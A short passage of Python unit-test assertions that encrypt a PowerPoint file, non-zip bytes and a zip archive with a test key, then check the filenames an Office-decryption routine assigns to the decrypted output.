    assert opened(encrypt_office(pptx, VELVET, spins=10))[1][0][0] == "decrypted.pptx"
    assert opened(encrypt_office(b"not a zip", VELVET, spins=10))[1][0][0] == "EncryptedPackage (decrypted)"
    assert opened(encrypt_office(make_zip({"a": b"b"}), VELVET, spins=10))[1][0][0] == "decrypted.zip"
